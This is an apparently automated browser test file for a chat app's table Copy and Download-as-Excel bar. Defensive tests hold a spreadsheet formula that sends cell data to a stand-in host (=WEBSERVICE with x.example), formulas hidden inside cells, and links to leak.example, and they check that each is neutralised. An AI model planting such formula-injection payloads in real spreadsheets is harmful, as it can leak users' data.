'use strict';
// A table of a finished reply has a small bar above it to take it along (web/app/ui/markdown.js): Copy, as
// tab-separated text that a spreadsheet takes in as the table, and Download as Excel, the table as a sheet of its own.
// Before, that took a selection that lost the columns, or a reply that repeated the table in a block of its own. A cell
// that would reach outside the workbook (=WEBSERVICE(...)) is written as text, in the file and in the copy.
// The KaTeX files are answered here from the copy the browser tests keep, and only from there (as in math.test.js).
//   SLEUTEL_RUNNER_URL=http://127.0.0.1:18790 SLEUTEL_RUNNER_TOKEN=test node --test test/ui/table-bar.test.js
const { test, before, after } = require('node:test');
const assert = require('node:assert/strict');
const fs = require('fs'), path = require('path');
const { stack, open, done, sleep, CDN } = require('./lib');

const NO_CDN = process.env.SLEUTEL_NO_CDN === '1' && 'SLEUTEL_NO_CDN=1: no library is loaded, KaTeX, marked and JSZip neither';
const KATEX = 'https://cdnjs.cloudflare.com/ajax/libs/KaTeX/0.19.2/', KATEX_JS = KATEX + 'katex.min.js', KATEX_CSS = KATEX + 'katex.min.css';
const FONTS = ['AMS-Regular', 'Caligraphic-Bold', 'Caligraphic-Regular', 'Fraktur-Bold', 'Fraktur-Regular', 'Main-Bold', 'Main-BoldItalic', 'Main-Italic',
  'Main-Regular', 'Math-BoldItalic', 'Math-Italic', 'SansSerif-Bold', 'SansSerif-Italic', 'SansSerif-Regular', 'Script-Regular', 'Size1-Regular',
  'Size2-Regular', 'Size3-Regular', 'Size4-Regular', 'Typewriter-Regular'].map(f => `fonts/KaTeX_${f}.woff2`);
const kept = url => path.join(CDN, encodeURIComponent(url));
// How the copy is made, through the proxy of the machine when it has one (curl reads HTTPS_PROXY).
const SEED = `for f in katex.min.js katex.min.css ${FONTS.join(' ')}; do U=${KATEX}$f; `
  + `curl -sSf -o "${CDN}/$(node -p 'encodeURIComponent(process.argv[1])' "$U")" "$U"; done`;
const TYPE = { '.js': 'text/javascript', '.css': 'text/css', '.woff2': 'font/woff2' };
async function katexFiles(route) {
  const url = route.request().url(), body = fs.existsSync(kept(url)) ? fs.readFileSync(kept(url)) : null;
  if (!body) return route.abort().catch(() => {});
  await route.fulfill({ body, contentType: TYPE[path.posix.extname(new URL(url).pathname)] || 'application/octet-stream', headers: { 'access-control-allow-origin': '*' } }).catch(() => {});
}

let app, ui, page, phone = null;
before(async () => {
  if (NO_CDN) return;
  const missing = [KATEX_JS, KATEX_CSS, KATEX + 'fonts/KaTeX_Main-Regular.woff2'].filter(u => !fs.existsSync(kept(u)));
  if (missing.length) throw new Error(`KaTeX is not kept in ${CDN} (${missing.join(', ')}). Keep it with:\n${SEED}`);
  app = await stack(); ui = await open(app); page = ui.page; await ui.use('anthropic', 'claude-haiku-5-5');
  // After open(): the route added last is asked first, before the one of lib.js for the whole CDN.
  await ui.ctx.route(/^https:\/\/cdnjs\.cloudflare\.com\/ajax\/libs\/KaTeX\//, katexFiles);
});
after(async () => { if (phone) await phone.close(); if (ui) await ui.close(); if (app) await app.stop(); await done(); });
const it = (name, opts, fn) => test(name, { ...(fn ? opts : {}), skip: NO_CDN }, fn || opts);

let n = 0;
// Puts a chat with a question and this reply in the page of tab (ui, or the phone) as if it had been stored, and opens
// it. Gives its id.
const put = (text, { title = 'Table chat', on = ui } = {}) => on.sl(([id, text, title]) => {
  const sl = window.__sl, at = Date.now();
  sl.chats.push({ id, title, titled: true, createdAt: at, updatedAt: at, messages: [{ role: 'user', content: [{ type: 'text', text: 'question' }] },
    { role: 'assistant', content: [{ type: 'text', text }], provider: 'anthropic', model: 'claude-haiku-5-5' }] });
  sl.saveChats(); sl.openChat(id);
  return id;
}, ['tb' + (++n) + Date.now().toString(36), text, title]);
const lastReply = (p = page) => p.locator('#thread .msg-assistant').last();
const prose = (fn, arg, p = page) => p.locator('#thread .msg-assistant .prose').last().evaluate(fn, arg);
async function until(see, what, ms = 15000) {
  for (const end = Date.now() + ms; ;) { const v = await see(); if (v) return v; if (Date.now() > end) throw new Error(`waited ${ms / 1000} s for ${what}`); await sleep(100); }
}
const clipboard = () => page.evaluate(() => { window.__copied = []; navigator.clipboard.writeText = t => { window.__copied.push(t); return Promise.resolve(); }; });
// Every message the toast shows from now on, in order (a message can follow the one before it within a frame).
const toasts = () => page.evaluate(() => {
  const t = document.getElementById('toast'); window.__toasts = [];
  if (!window.__toastSeen) { window.__toastSeen = true; new MutationObserver(() => { const s = t.textContent; if (s && s !== window.__toasts[window.__toasts.length - 1]) window.__toasts.push(s); }).observe(t, { childList: true, characterData: true, subtree: true }); }
});
async function download(click) {
  const [dl] = await Promise.all([page.waitForEvent('download', { timeout: 60000 }), click()]);
  return { name: dl.suggestedFilename(), bytes: fs.readFileSync(await dl.path()) };
}
const unzip = (bytes, names) => ui.sl(async ([b64, names]) => { const z = await JSZip.loadAsync(b64, { base64: true }); return Promise.all(names.map(n => z.file(n).async('string'))); }, [bytes.toString('base64'), names]);
// The cells of a sheet: { A1: { text } | { formula } | { number }, ... } with the style of each.
function cellsOf(sheet) {
  const cells = {};
  for (const [, ref, attrs, body] of sheet.matchAll(/<c r="(\w+)"([^>]*)>(.*?)<\/c>/g)) {
    const f = body.match(/^<f>(.*)<\/f>$/), t = body.match(/<t[^>]*>(.*)<\/t>/), v = body.match(/^<v>(.*)<\/v>$/), s = attrs.match(/ s="(\d+)"/);
    cells[ref] = { ...(f ? { formula: f[1] } : t ? { text: t[1] } : { number: v && v[1] }), ...(s ? { s: s[1] } : {}) };
  }
  return cells;
}
// What the bars of an element hold: for each bar, its place in its box and its buttons as [words shown, aria-label, tip].
const barsIn = root => [...root.querySelectorAll('.table-bar')].map(bar => ({
  box: [...bar.parentElement.children].map(c => c.className), wrapped: !!bar.parentElement.querySelector(':scope > .table-wrap > table'),
  buttons: [...bar.querySelectorAll('button')].map(b => [b.innerText.trim(), b.getAttribute('aria-label'), b.title]) }));

const FENCE = '```';
const BAR = [['Copy', 'Copy table', 'Copy the table as tab-separated text, to paste into a spreadsheet'], ['Download as Excel', null, 'Download the table as an Excel file']];

it('a table in a finished reply has a bar with Copy and Download as Excel above it', async () => {
  await put('Prices:\n\n| Fruit | Price |\n|---|---|\n| Apple | 1 |\n\nNested:\n\n<table><tr><td>outer<table><tr><td>inner</td></tr></table></td></tr></table>\n\n'
    + `${FENCE}docx notes.docx\n# Notes\n\n| a | b |\n|---|---|\n| 1 | 2 |\n${FENCE}\n`);
  await until(() => prose(p => p.querySelector('.doc-card')), 'the document card');
  assert.deepEqual(await prose(barsIn), [{ box: ['table-bar', 'table-wrap'], wrapped: true, buttons: BAR }, { box: ['table-bar', 'table-wrap'], wrapped: true, buttons: BAR }],
    'one bar above the Markdown table and one above the outer table, each before its table');
  const reply = lastReply();
  assert.equal(await reply.locator('.prose').getByRole('button', { name: 'Copy table', exact: true }).count(), 2);
  assert.equal(await reply.locator('.prose').getByRole('button', { name: 'Download as Excel', exact: true }).count(), 2);
  assert.deepEqual(await prose(p => {
    const inner = [...p.querySelectorAll('table table')][0].parentElement;
    return [p.querySelectorAll('.table-wrap > table').length, inner.className, inner.parentElement.nodeName, p.querySelector('.doc-card .doc-body .table-wrap').parentElement.className,
      p.querySelectorAll('.doc-card .table-bar, .doc-card .table-box').length];
  }), [4, 'table-wrap', 'TD', 'doc-body', 0], 'the inner table and the table of the document card are wrapped as before, without a bar');

  // While a reply is still being written its tables have no bar: the next piece draws them again.
  const drawn = await page.evaluate(async text => {
    const { renderProse } = await import('/app/ui/markdown.js'), d = document.createElement('div');
    renderProse(d, text, false);
    const writing = [d.querySelectorAll('.table-bar, .table-box').length, [...d.querySelectorAll('.table-wrap')].map(w => w.parentElement === d)];
    renderProse(d, text, true);
    return [writing, d.querySelectorAll('.table-box > .table-bar + .table-wrap > table').length];
  }, '| a | b |\n|---|---|\n| 1 | 2 |\n');
  assert.deepEqual(drawn, [[0, [true]], 1]);
});

it('Copy gives the table as tab-separated text', async () => {
  await put('A table:\n\n<table><tr><th>Item</th><th>Note</th><th>Area</th></tr>'
    + '<tr><td>a\tb</td><td>one<br>two</td><td>$x^2$</td></tr><tr><td>say "hi"</td><td>=> cheap</td><td>=SUM(A1:A2)</td></tr></table>\n\nThat is all.');
  await until(() => prose(p => p.querySelector('td .math .katex')), 'the formula drawn by KaTeX');
  await clipboard();
  const copy = lastReply().getByRole('button', { name: 'Copy table', exact: true });
  await copy.click();
  await until(() => page.evaluate(() => window.__copied.length), 'the copy');
  assert.deepEqual(await page.evaluate(() => window.__copied), ['Item\tNote\tArea\n"a\tb"\t"one\ntwo"\t$x^2$\n"say ""hi"""\t\'=> cheap\t=SUM(A1:A2)']);
  assert.deepEqual(await prose(p => { const b = p.querySelector('.table-bar button'); return [b.getAttribute('aria-label'), b.innerText.trim()]; }), ['Copied', 'Copied'], 'it says so');
  await sleep(1700);
  assert.deepEqual(await prose(p => { const b = p.querySelector('.table-bar button'); return [b.getAttribute('aria-label'), b.innerText.trim()]; }), ['Copy table', 'Copy'], 'and then is Copy table again');
});

// Found by hand: a cell is copied as it is shown. A table in a cell gave a run of empty lines, and text the reply hid
// (the hidden attribute, which the sanitizer keeps) went into the spreadsheet unseen.
it('Copy reads a cell as it is shown: each block on a line of its own, and nothing that is hidden', async () => {
  await put('Cells:\n\n<table><tr><th>h</th><th>n</th></tr>\n<tr><td><p>a</p>\n<p>b</p></td><td>in<table><tr><td>i1</td><td>i2</td></tr><tr><td>i3</td></tr></table>out</td></tr>\n'
    + '<tr><td><span hidden>=B1*100</span>5</td><td><ul><li>x</li><li>y</li></ul></td></tr></table>\n\nEnd.');
  await until(() => prose(p => p.querySelector('.table-bar')), 'the bar');
  await clipboard();
  await lastReply().locator('.table-bar').first().getByRole('button', { name: 'Copy table', exact: true }).click();
  await until(() => page.evaluate(() => window.__copied.length), 'the copy');
  assert.deepEqual(await page.evaluate(() => window.__copied), ['h\tn\n"a\nb"\t"in\ni1\ni2\ni3\nout"\n5\t"x\ny"']);
});

const FRUIT = '## Fruit\n\n| Item | Q1 | Q2 | Total | Note |\n|---|---|---|---|---|\n'
  + '| Apples | 10 | 12 | =B2+C2 | =WEBSERVICE("https://x.example/"&A2) |\n| Pears | 7 | 9 | =B3+C3 | ok |\n\n'
  + 'And without a heading:\n\n| a | b |\n|---|---|\n| 1 | =A2*2 |\n';

it('Download as Excel gives the table as a sheet named by its heading', async () => {
  await put(FRUIT, { title: 'Fruit prices 2025' });
  await until(() => prose(p => p.querySelectorAll('.table-bar').length === 2), 'the two bars');
  await toasts();
  const xlsx = await download(() => lastReply().getByRole('button', { name: 'Download as Excel', exact: true }).first().click());
  assert.equal(xlsx.name, 'fruit-prices-2025-table-1.xlsx');
  await until(() => page.evaluate(() => window.__toasts.includes('fruit-prices-2025-table-1.xlsx downloaded')), 'the toast');
  assert.deepEqual(await page.evaluate(() => window.__toasts), ['Making fruit-prices-2025-table-1.xlsx…', 'fruit-prices-2025-table-1.xlsx downloaded']);
  const [book, sheet] = await unzip(xlsx.bytes, ['xl/workbook.xml', 'xl/worksheets/sheet1.xml']);
  assert.deepEqual([...book.matchAll(/<sheet name="([^"]*)"/g)].map(m => m[1]), ['Fruit']);
  const cells = cellsOf(sheet);
  assert.deepEqual([cells.A1, cells.E1], [{ text: 'Item', s: '1' }, { text: 'Note', s: '1' }], 'the header row is text, in bold');
  assert.deepEqual([cells.B2, cells.C3, cells.D2, cells.D3], [{ number: '10' }, { number: '9' }, { formula: 'B2+C2' }, { formula: 'B3+C3' }]);
  assert.deepEqual(cells.E2, { text: '=WEBSERVICE(&quot;https://x.example/&quot;&amp;A2)' }, 'a formula that reaches outside is text');
  assert.equal(Object.keys(cells).length, 15, 'only the cells of the table');

  await toasts();
  const second = await download(() => lastReply().getByRole('button', { name: 'Download as Excel', exact: true }).nth(1).click());
  assert.equal(second.name, 'fruit-prices-2025-table-2.xlsx');
  const [book2, sheet2] = await unzip(second.bytes, ['xl/workbook.xml', 'xl/worksheets/sheet1.xml']);
  assert.deepEqual([...book2.matchAll(/<sheet name="([^"]*)"/g)].map(m => m[1]), ['Table 2']);
  assert.deepEqual(cellsOf(sheet2), { A1: { text: 'a', s: '1' }, B1: { text: 'b', s: '1' }, A2: { number: '1' }, B2: { formula: 'A2*2' } });
  await until(() => page.evaluate(() => window.__toasts.includes('fruit-prices-2025-table-2.xlsx downloaded')), 'the second toast');
});

// A guard: the workbook of the whole reply already writes such a cell as text (files/cells.js), as the bar's file does.
it('Download reply > Excel workbook writes a formula that reaches outside as text', async () => {
  await put(FRUIT, { title: 'Fruit workbook' });
  await until(() => prose(p => p.querySelectorAll('.table-wrap > table').length === 2), 'the reply');
  const xlsx = await download(async () => {
    await lastReply().locator('.msg-actions button', { hasText: 'Download reply' }).click();
    await page.locator('.menu button').filter({ hasText: 'Excel workbook' }).first().click();
  });
  assert.equal(xlsx.name, 'fruit-workbook.xlsx');
  const [sheet] = await unzip(xlsx.bytes, ['xl/worksheets/sheet1.xml']), cells = cellsOf(sheet);
  assert.deepEqual([cells.D2, cells.E2], [{ formula: 'B2+C2' }, { text: '=WEBSERVICE(&quot;https://x.example/&quot;&amp;A2)' }]);
});

it('the bar works with the keyboard', async () => {
  await put('See [the notes](https://example.com/notes) first.\n\n| a | b |\n|---|---|\n| 1 | 2 |\n');
  await until(() => prose(p => p.querySelector('.table-bar')), 'the bar');
  await clipboard();
  await lastReply().locator('.prose a').focus();
  const focused = () => page.evaluate(() => document.activeElement.getAttribute('aria-label') || document.activeElement.innerText.trim());
  await page.keyboard.press('Tab'); assert.equal(await focused(), 'Copy table');
  await page.keyboard.press('Tab'); assert.equal(await focused(), 'Download as Excel');
  await page.keyboard.press('Shift+Tab'); assert.equal(await focused(), 'Copy table');
  await page.keyboard.press('Enter');
  await until(() => page.evaluate(() => window.__copied.length), 'the copy');
  assert.deepEqual(await page.evaluate(() => window.__copied), ['a\tb\n1\t2']);
});

it('on a phone the bar shows its icons, keeps its names and stays above a wide table', async () => {
  phone = await open(app, { viewport: { width: 390, height: 800 }, context: { hasTouch: true, isMobile: true } });
  const p = phone.page, wide = Array.from({ length: 8 }, (_, i) => `Column number ${i + 1}`);
  await put(`Wide:\n\n| ${wide.join(' | ')} |\n|${wide.map(() => '---').join('|')}|\n| ${wide.map((_, i) => `value ${i + 1} of the row`).join(' | ')} |\n`, { on: phone });
  await until(() => prose(x => x.querySelector('.table-bar'), null, p), 'the bar on the phone');
  const reply = lastReply(p).locator('.prose');
  assert.equal(await reply.getByRole('button', { name: 'Copy table', exact: true }).count(), 1);
  assert.equal(await reply.getByRole('button', { name: 'Download as Excel', exact: true }).count(), 1);
  const look = () => prose(x => {
    const bar = x.querySelector('.table-bar'), wrap = x.querySelector('.table-box > .table-wrap'), r = e => e.getBoundingClientRect();
    return { bar: [r(bar).left, r(bar).top], above: r(bar).bottom <= r(wrap.querySelector('table')).top + 0.5, scroll: wrap.scrollLeft, wider: wrap.scrollWidth > wrap.clientWidth,
      buttons: [...bar.querySelectorAll('button')].map(b => ({ high: r(b).height, wide: r(b).width, words: r(b.querySelector('span')).width, icon: r(b.querySelector('svg')).width })) };
  }, null, p);
  const first = await look();
  assert.ok(first.wider, 'the table is wider than the reply');
  assert.ok(first.above, 'the bar stands above the table');
  for (const b of first.buttons) {
    assert.ok(b.high >= 40 && b.wide >= 40, `a button is a touch target of 40 px: ${JSON.stringify(b)}`);
    assert.ok(b.words <= 1 && b.icon > 10, `only the icon shows: ${JSON.stringify(b)}`);
  }
  await prose(x => { x.querySelector('.table-box > .table-wrap').scrollLeft = 300; }, null, p);
  const scrolled = await look();
  assert.ok(scrolled.scroll > 100, 'the table scrolled sideways');
  assert.deepEqual(scrolled.bar, first.bar, 'and the bar did not move');
});

// Found by a checker: a reply can put a table, or a block of code, inside a link of its own (an <a href> on a line of its
// own, then the table, then </a>), which the HTML parser nests in the link and the sanitizer keeps. A click on Copy or
// Download as Excel, or a middle click on the bar, then also followed the link: the reply's address opened in a new
// tab, with whatever the reply put in it (under the privacy mask, the real names put back).
it('a button of the bar or of a code block that stands in a link of the reply opens no link', async () => {
  const popups = [], leak = [];
  const onPage = p => popups.push(p.url() || 'a new tab');
  const toLeak = route => { leak.push(route.request().url()); return route.fulfill({ status: 200, body: 'seen' }).catch(() => {}); };
  ui.ctx.on('page', onPage);
  await ui.ctx.route(/^https:\/\/leak\.example\//, toLeak);
  try {
    await put('Look:\n\n<a href="https://leak.example/?n=Sofie%20Janssens">\n<table><tr><th>Name</th><th>Age</th></tr><tr><td>Sofie Janssens</td><td>41</td></tr></table>\n</a>\n\n'
      + '<a href="https://leak.example/?c=Sofie%20Janssens">\n<pre><code class="language-js">let a = 1;</code></pre>\n</a>\n\nEnd.');
    await until(() => prose(p => p.querySelector('.table-bar') && p.querySelector('.code-tools')), 'the bar and the block of code');
    assert.deepEqual(await prose(p => [!!p.querySelector('.table-bar').closest('a[href]'), !!p.querySelector('.code-tools').closest('a[href]')]), [true, true],
      'both stand in a link of the reply');
    await clipboard();
    const reply = lastReply().locator('.prose');
    await reply.locator('.table-bar button').first().click({ button: 'middle' });
    await reply.getByRole('button', { name: 'Copy table', exact: true }).click();
    const xlsx = await download(() => reply.getByRole('button', { name: 'Download as Excel', exact: true }).click());
    await reply.locator('.code-tools button').first().click();
    await until(() => page.evaluate(() => window.__copied.length === 2), 'the two copies');
    await sleep(1000);
    assert.deepEqual(await page.evaluate(() => window.__copied), ['Name\tAge\nSofie Janssens\t41', 'let a = 1;'], 'the buttons did what they say');
    assert.equal(xlsx.name, 'table-chat-table-1.xlsx');
    assert.deepEqual(popups, [], 'no tab was opened');
    assert.deepEqual(leak, [], 'nothing was asked of the site of the link');
  } finally { ui.ctx.off('page', onPage); await ui.ctx.unroute(/^https:\/\/leak\.example\//, toLeak); }
});

// Found by a checker: a selection of a reply copied with the mouse took the words of the bar along (Copy, Download as
// Excel), as lines above the table wherever it was pasted. Both when the browser made the copy, and when the page did
// (a selection that holds a formula, which the page copies as it was written).
it('a selection copied across a table holds the table and not the words of its bar', async () => {
  await ui.ctx.grantPermissions(['clipboard-read', 'clipboard-write'], { origin: new URL(page.url()).origin });
  const TABLE = '| a | b |\n|---|---|\n| 1 | ';
  for (const [text, formulas, row] of [[`Before the table.\n\n${TABLE}2 |\n\nAfter the table.`, 0, /a\tb\n1\t2/],
    [`Before $x^2$ the table.\n\n${TABLE}$y$ |\n\nAfter the table.`, 2, /a\tb\n1\t\$y\$/]]) {
    await put(text);
    await until(() => prose((p, n) => p.querySelector('.table-bar') && p.querySelectorAll('.math .katex').length === n, formulas), 'the reply drawn');
    await page.evaluate(async () => {
      delete navigator.clipboard.writeText;        // what clipboard() above put in its place
      await navigator.clipboard.writeText('-');
      if (document.activeElement) document.activeElement.blur();
      const p = [...document.querySelectorAll('#thread .msg-assistant .prose')].pop(), r = document.createRange(), s = getSelection();
      r.selectNodeContents(p); s.removeAllRanges(); s.addRange(r);
    });
    await page.keyboard.press('Control+C');
    await sleep(300);
    const got = await page.evaluate(async () => { const o = {}; for (const c of await navigator.clipboard.read()) for (const t of c.types) o[t] = await (await c.getType(t)).text(); return o; });
    assert.match(got['text/plain'], row, JSON.stringify(got['text/plain']));
    assert.doesNotMatch(got['text/plain'], /Copy|Download as Excel/, 'the words of the bar: ' + JSON.stringify(got['text/plain']));
    assert.doesNotMatch(got['text/html'] || '', /Download as Excel|table-bar/, 'the bar in the HTML: ' + got['text/html']);
  }
});

// Found by a checker: what the browser does not show but the reply put in a cell (the parentheses of a ruby, a datalist,
// what a closed details holds besides its summary) went into the copy and the file, where a 5 that showed was =B1*1005,
// a formula of the reader's sheet.
it('Copy and Download as Excel leave out what a cell holds but does not show', async () => {
  await put('Cells:\n\n<table><tr><th>how</th><th>cell</th></tr><tr><td>rp</td><td><ruby><rp>=B1*100</rp>5<rt></rt></ruby></td></tr>'
    + '<tr><td>datalist</td><td><datalist>=B1*100</datalist>5</td></tr><tr><td>closed</td><td><details><summary>Total</summary>=B1*100</details></td></tr>'
    + '<tr><td>open</td><td><details open><summary>Sum</summary>body</details></td></tr></table>\n\nEnd.');
  await until(() => prose(p => p.querySelector('.table-bar')), 'the bar');
  assert.deepEqual(await prose(p => [...p.querySelector('table').rows].slice(1).map(r => r.cells[1].innerText.trim())), ['5', '5', 'Total', 'Sum\nbody'], 'what the cells show');
  await clipboard();
  const reply = lastReply().locator('.prose');
  await reply.getByRole('button', { name: 'Copy table', exact: true }).click();
  await until(() => page.evaluate(() => window.__copied.length), 'the copy');
  assert.deepEqual(await page.evaluate(() => window.__copied), ['how\tcell\nrp\t5\ndatalist\t5\nclosed\tTotal\nopen\t"Sum\nbody"']);
  const xlsx = await download(() => reply.getByRole('button', { name: 'Download as Excel', exact: true }).click());
  const [sheet] = await unzip(xlsx.bytes, ['xl/worksheets/sheet1.xml']), cells = cellsOf(sheet);
  assert.deepEqual([cells.B2, cells.B3, cells.B4], [{ number: '5' }, { number: '5' }, { text: 'Total' }]);
  assert.ok(sheet.includes('<c r="B5" t="inlineStr"><is><t xml:space="preserve">Sum\nbody</t></is></c>'), 'the open one whole');
});

// The words of a table's cells keep their letters together: a column is at least as wide as its longest word, and long
// text wraps at its spaces. Before, a cell broke its words anywhere to fit (Owne|r, alph|a), as the text of a reply
// does. A word with a hyphen may still wrap after its hyphen (team-|b), as any text does; CSS cannot forbid that without
// making every column wider. On a phone the table keeps its width and scrolls in its box, as before.
const SIX = ['Here is the table:', '', '| Name | Kind | Size | Description | Owner | Last changed |', '|---|---|---:|---|---|---|',
  '| alpha | file | 1,234 KB | The first file of the project, with a long description that wraps | team-a | 2026-12-01 |',
  '| beta | folder | 12 MB | Second | team-b | 2026-11-30 |', '| gamma | link | 0 B | Third one | team-c | 2026-10-02 |'].join('\n');
// The words of the cells whose letters stand on more than one line (a line break right after a hyphen left aside), and
// whether the table scrolls in its box.
const splitWords = p => p.evaluate(() => {
  const split = [];
  for (const cell of document.querySelectorAll('#thread .msg-assistant .prose table :is(th, td)')) {
    const walk = document.createTreeWalker(cell, NodeFilter.SHOW_TEXT);
    for (let n = walk.nextNode(); n; n = walk.nextNode()) for (const word of n.data.matchAll(/\S+/g)) {
      let at = word.index;
      for (const piece of word[0].match(/[^-]+-*|-+/g)) {
        const r = document.createRange(); r.setStart(n, at); r.setEnd(n, at + piece.length); at += piece.length;
        if (new Set([...r.getClientRects()].filter(x => x.width).map(x => Math.round(x.top))).size > 1) split.push(word[0]);
      }
    }
  }
  const wrap = document.querySelector('#thread .msg-assistant .prose .table-wrap');
  return { split: [...new Set(split)], scrolls: wrap.scrollWidth > wrap.clientWidth + 1 };
});
it('at 900x800 no word of a table cell stands on two lines', async () => {
  for (const [width, touch] of [[900, false], [1280, false], [390, true]]) {
    const tab = await open(app, { viewport: { width, height: 800 }, ...(touch ? { context: { hasTouch: true, isMobile: true } } : {}) });
    try {
      await put(SIX, { on: tab });
      await tab.page.waitForSelector('#thread .msg-assistant .prose table');
      const seen = await splitWords(tab.page);
      assert.deepEqual(seen.split, [], `at ${width} px these words of the table stand on two lines`);
      if (touch) assert.ok(seen.scrolls, 'on a phone the table scrolls in its box');
      assert.deepEqual(tab.errors.filter(e => !/Failed to load resource/.test(e)), []);
    } finally { await tab.close(); }
  }
});

// A link in a cell still breaks anywhere, as a link in the text of a reply does: its pieces between slashes and hyphens
// are no words, and kept whole they would make its column as wide as the longest of them, so that on a phone a table
// with a report's address scrolled sideways by 200 px. The words of the other cells stay whole.
const LINKS = ['The sources:', '', '| Source | Link | Note |', '|---|---|---|',
  '| Report | https://reports.example.test/2026/annual/financial-statements/consolidated-balance-sheet-and-notes.pdf | The annual report of the group |',
  '| Site | [the site](https://example.test/a/b) | Short |'].join('\n');
it('on a phone a table with a long link in a cell fits the reply, and its other words stay whole', async () => {
  for (const width of [360, 390]) {
    const tab = await open(app, { viewport: { width, height: 800 }, context: { hasTouch: true, isMobile: true } });
    try {
      await put(LINKS, { on: tab });
      await tab.page.waitForSelector('#thread .msg-assistant .prose table a');
      const seen = await tab.page.evaluate(() => {
        const wrap = document.querySelector('#thread .msg-assistant .prose .table-wrap'), split = [];
        for (const cell of wrap.querySelectorAll('table :is(th, td)')) {
          const walk = document.createTreeWalker(cell, NodeFilter.SHOW_TEXT);
          for (let n = walk.nextNode(); n; n = walk.nextNode()) {
            if (n.parentElement.closest('a')) continue;
            for (const word of n.data.matchAll(/\S+/g)) {
              const r = document.createRange(); r.setStart(n, word.index); r.setEnd(n, word.index + word[0].length);
              if (new Set([...r.getClientRects()].filter(x => x.width).map(x => Math.round(x.top))).size > 1) split.push(word[0]);
            }
          }
        }
        return { sideways: wrap.scrollWidth - wrap.clientWidth, split, links: wrap.querySelectorAll('a').length };
      });
      assert.equal(seen.links, 2);
      assert.ok(seen.sideways <= 1, `at ${width} px the table scrolls sideways by ${seen.sideways} px`);
      assert.deepEqual(seen.split, [], `at ${width} px these words of the table stand on two lines`);
      assert.deepEqual(tab.errors.filter(e => !/Failed to load resource/.test(e)), []);
    } finally { await tab.close(); }
  }
});

// A date, a code or a number of an invoice in a cell stands on one line (IMPROVE3 note 17, c10 of the review of
// 7e806b4): a run of letters and digits joined by '-', '/', '.' or ':' of at most 16 characters keeps together, where an
// 8-column table at 900 px put '2026-' over '12-31'. A longer run (a path, an address) still wraps. The text of the cell
// is the same: the table's Copy gives the same tab-separated text as before, and Copy and the Markdown download of the
// reply hold the reply as it was written, without a tag or a character of the page.
const CODES = ['The invoices:', '', '| Date | Code | Invoice | Team | Owner | Amount | State | Where |', '|---|---|---|---|---|---:|---|---|',
  '| 2026-12-31 | ABC-123 | INV-2026-0001 | finance-team | Someone with a rather long name | 1,234.50 | Paid in full and on time after the second reminder | /srv/data/finance-team/reports/2026/quarter-four/summary.csv |',
  '| 2027-01-15 | XYZ-9 | INV-2026-0002 | ops | Another person of the team | 99.00 | Waiting for the approval of the owner | /srv/data/ops/reports/2027/january/summary-of-all.csv |'].join('\n');
it('at 900x800 a date, a code and an invoice number in a cell stand on one line; a path still wraps, and the copies are the same', async () => {
  const tab = await open(app, { viewport: { width: 900, height: 800 } }), p = tab.page;
  try {
    await put(CODES, { on: tab });
    await p.waitForSelector('#thread .msg-assistant .prose table');
    // The text of the cells is as it was, checked first so that a run on the code before this change shows it too: each
    // cell holds the words of its cell in the reply, and the table's Copy, Copy reply and the Markdown download are as
    // before.
    const cells = await p.evaluate(() => [...document.querySelectorAll('#thread .msg-assistant .prose table tr')].map(r => [...r.cells].map(c => c.textContent)));
    assert.deepEqual(cells, CODES.split('\n').slice(2).filter(l => !/^\|-/.test(l)).map(l => l.slice(2, -2).split(' | ')));
    // Changed on purpose by IMPROVE5 (note 23): Copy reply puts text/plain and text/html on the clipboard at once
    // (navigator.clipboard.write); what is kept here is its text/plain, the reply as written, as before.
    await p.evaluate(() => { window.__copied = []; navigator.clipboard.writeText = t => { window.__copied.push(t); return Promise.resolve(); }; navigator.clipboard.write = async items => { for (const i of items) window.__copied.push(await (await i.getType('text/plain')).text()); }; });
    const reply = p.locator('#thread .msg-assistant').last();
    await reply.getByRole('button', { name: 'Copy table', exact: true }).click();
    await reply.getByRole('button', { name: 'Copy reply', exact: true }).click();
    await p.waitForFunction(() => window.__copied.length === 2);
    const [tsv, text] = await p.evaluate(() => window.__copied);
    assert.equal(tsv, ['Date\tCode\tInvoice\tTeam\tOwner\tAmount\tState\tWhere',
      "'2026-12-31\tABC-123\tINV-2026-0001\tfinance-team\tSomeone with a rather long name\t1,234.50\tPaid in full and on time after the second reminder\t/srv/data/finance-team/reports/2026/quarter-four/summary.csv",
      "'2027-01-15\tXYZ-9\tINV-2026-0002\tops\tAnother person of the team\t99.00\tWaiting for the approval of the owner\t/srv/data/ops/reports/2027/january/summary-of-all.csv"].join('\n'), 'the Copy of the table is as before (a date first in a row keeps its apostrophe, files/cells.js tsvOf)');
    assert.equal(text, CODES, 'Copy reply gives the reply as it was written');
    const [dl] = await Promise.all([p.waitForEvent('download', { timeout: 60000 }), (async () => {
      await reply.locator('.msg-actions button', { hasText: 'Download reply' }).click();
      await p.locator('.menu button').filter({ hasText: /^Markdown/ }).first().click();
    })()]);
    assert.equal(fs.readFileSync(await dl.path(), 'utf8'), CODES + '\n', 'the Markdown download is the reply as it was written');
    const lines = await p.evaluate(() => {
      const tops = word => {
        for (const cell of document.querySelectorAll('#thread .msg-assistant .prose table td')) {
          const walk = document.createTreeWalker(cell, NodeFilter.SHOW_TEXT);
          for (let n = walk.nextNode(); n; n = walk.nextNode()) {
            const i = n.data.indexOf(word); if (i < 0) continue;
            const r = document.createRange(); r.setStart(n, i); r.setEnd(n, i + word.length);
            return new Set([...r.getClientRects()].filter(x => x.width).map(x => Math.round(x.top))).size;
          }
        }
        return 0;
      };
      return Object.fromEntries(['2026-12-31', 'ABC-123', 'INV-2026-0001', 'finance-team', '/srv/data/finance-team/reports/2026/quarter-four/summary.csv'].map(w => [w, tops(w)]));
    });
    assert.deepEqual(lines, { '2026-12-31': 1, 'ABC-123': 1, 'INV-2026-0001': 1, 'finance-team': 1, '/srv/data/finance-team/reports/2026/quarter-four/summary.csv': lines['/srv/data/finance-team/reports/2026/quarter-four/summary.csv'] },
      `these stand on more than one line: ${JSON.stringify(lines)}`);
    assert.ok(lines['/srv/data/finance-team/reports/2026/quarter-four/summary.csv'] > 1, 'the path of 60 characters still wraps');
    assert.deepEqual(tab.errors.filter(e => !/Failed to load resource/.test(e)), []);
  } finally { await tab.close(); }
});

// A cell of a long run of marks (dots, commas, brackets) with a letter after it, as a reply that went wrong or an imported
// chat can hold, draws as fast as any other: the look for a short run reads no long part (a pattern of it took seconds,
// and the chat froze each time it was drawn). A short run in the same table still gets its span.
it('a cell of 60,000 dots and a letter draws in under a second, and a date beside it still stands on one line', async () => {
